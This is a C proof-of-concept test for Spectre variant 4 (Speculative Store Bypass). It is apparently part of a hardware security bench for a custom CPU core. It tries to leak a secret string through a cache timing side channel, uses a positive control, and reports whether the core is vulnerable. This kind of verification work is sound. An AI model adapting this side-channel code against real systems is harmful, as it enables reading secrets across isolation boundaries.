/**
 * spectre-v4: Speculative Store Bypass (SSB), multi-byte attempt.
 *
 * Variant 4 lets a younger load speculatively bypass an older store whose
 * address is not yet resolved, reading a stale value.  With the Store-Set
 * memory dependence predictor enabled (rapt_lsu_store_set.sv,
 * RAPT_LSU_MDP_ENTRIES > 0) a load whose PC is not marked dependent
 * (ioq_mdp_wait = 0) does issue past an older unresolved store
 * (ioq_spec_issued, rapt_ioq_disambig.sv).  When the store resolves to an
 * overlapping address the load replays INSIDE the IOQ (spec_replay_done) with
 * no pipeline flush and the MDP marks the PC dependent, so the ARCHITECTURAL
 * value is always the correctly forwarded one: no stale byte survives to be
 * leaked architecturally.  This PoC attempts to leak a secret string through
 * the architectural stale value and confirms that none survives, with a live
 * positive control proving the probe channel registers a forwarded value.
 * The transient residue a speculative bypass can leave before the replay is
 * probed separately by spec-store-bypass.c (the single-byte transient form).
 * With MDP disabled the load is ordered behind the unresolved store outright.
 */
#include "bench.h"

#ifndef SECURITY_ATTACK_ROUNDS
#define SECURITY_ATTACK_ROUNDS 80
#endif
#ifndef SECURITY_SECRET_LEN
#define SECURITY_SECRET_LEN 8
#endif

static uint8_t target_line[SC_LINE_BYTES]
    __attribute__((aligned(SC_LINE_BYTES)));
/* volatile forces a real memory load of ptr_slot[0] so the store address is
 * genuinely unresolved; otherwise the compiler folds p == q and the SSB window
 * collapses to a tautology (see spec-store-bypass.c). */
static uint8_t *volatile ptr_slot[8] __attribute__((aligned(SC_LINE_BYTES)));
static uint8_t probe_array[SC_PROBE_ENTRIES * SC_PROBE_STRIDE]
    __attribute__((aligned(SC_PAGE_BYTES)));
static const char secret_str[] = "The Magic Words are Squeamish Ossifrage.";

int main(void) {
  if (sc_time_selfcheck("spectre-v4") != 0)
    return 1;
  sc_geom_t g;
  sc_calibrate(&g);
  if (sc_evict_selftest_core(&g) != 0) {
    printf("SCRESULT spectre-v4 ERROR reason=evict\n");
    return 1;
  }
  ptr_slot[0] = target_line;
  uint8_t *q = target_line;
  for (int i = 0; i < SC_PROBE_ENTRIES; i++)
    probe_array[(uintptr_t)i * SC_PROBE_STRIDE] = 0;
  sc_fence();
  uint32_t R = SECURITY_ATTACK_ROUNDS;

  /* Positive control: architectural forwarding of a known value registers.
   * L1-only scoring isolates the freshly forwarded line from the L2 residue
   * sc_evict_capacity leaves behind (LFSR replacement), so the argmax is the
   * touched index rather than a persistently L2-resident artifact. */
  sc_score_t pos;
  sc_score_reset(&pos);
  for (uint32_t r = 0; r < R; r++) {
    sc_evict_capacity(&g);
    target_line[0] = 0x42;
    sc_fence();
    uint8_t *p = ptr_slot[0];
    *p = 0x42;
    uint8_t leaked = *q;
    volatile uint8_t t = probe_array[(uintptr_t)leaked * SC_PROBE_STRIDE];
    (void)t;
    sc_fence();
    sc_probe_array_pos_l1(probe_array, &g, &pos, 0xa11ce + r, 0x42);
    pos.rounds++;
  }
  int pos_ok = sc_pos_ok(&pos, 0x42, R);

  /* Multi-byte SSB attempt: stale value would be the pre-store secret byte. */
  uint32_t stale_total = 0;
  int matched = 0;
  printf("[spectre-v4] attempting %d-byte SSB leak:\n", SECURITY_SECRET_LEN);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++) {
    uint8_t stale = (uint8_t)secret_str[i];
    uint32_t stale_cnt = 0;
    sc_score_t atk;
    sc_score_reset(&atk);
    for (uint32_t r = 0; r < R; r++) {
      sc_evict_capacity(&g);
      target_line[0] = stale;       /* pre-store value = secret byte */
      sc_fence();
      sc_evict_l1((const void *)ptr_slot, &g); /* cold store address */
      sc_evict_l2((const void *)ptr_slot, &g);
      sc_fence();
      uint8_t *p = ptr_slot[0];     /* unresolved store address */
      *p = 0x00;                    /* older store overwrites */
      uint8_t leaked = *q;          /* younger load: stale if SSB */
      if (leaked == stale)
        stale_cnt++;
      volatile uint8_t t = probe_array[(uintptr_t)leaked * SC_PROBE_STRIDE];
      (void)t;
      sc_fence();
      sc_probe_array(probe_array, &g, &atk, 0x51de + r);
      atk.rounds++;
    }
    int got = sc_argmax(&atk);
    stale_total += stale_cnt;
    matched += (got == stale && stale_cnt > R / 4);
    printf("  [%2d] stale=0x%02x got=0x%02x stale_reads=%u/%u\n",
           i, stale, got, (unsigned)stale_cnt, (unsigned)R);
  }
  int multibit_ok = pos_ok && matched >= (SECURITY_SECRET_LEN + 1) / 2;
  printf("SCRESULT spectre-v4 %s pos=%d stale_total=%u rounds=%u\n",
         !pos_ok ? "INCONCLUSIVE"
                 : ((stale_total > R / 4) ? "VULNERABLE" : "NOT_VULNERABLE"),
         pos_ok, (unsigned)stale_total, (unsigned)R);
  printf("SCRESULT spectre-v4-multibit %s pos=%d leaked=%d/%d rounds=%u\n",
         !pos_ok ? "INCONCLUSIVE" : (multibit_ok ? "VULNERABLE" : "NOT_VULNERABLE"),
         pos_ok, matched, SECURITY_SECRET_LEN, (unsigned)R);
  if (stale_total > R / 4 || multibit_ok)
    printf("[spectre-v4] VULNERABLE: architectural stale value leaked\n");
  else if (!pos_ok)
    printf("[spectre-v4] INCONCLUSIVE: positive control failed\n");
  else
    printf("[spectre-v4] NOT VULNERABLE: no architectural stale byte survives "
           "(IOQ replay corrects the bypassed load, control live)\n");
  return 0;
}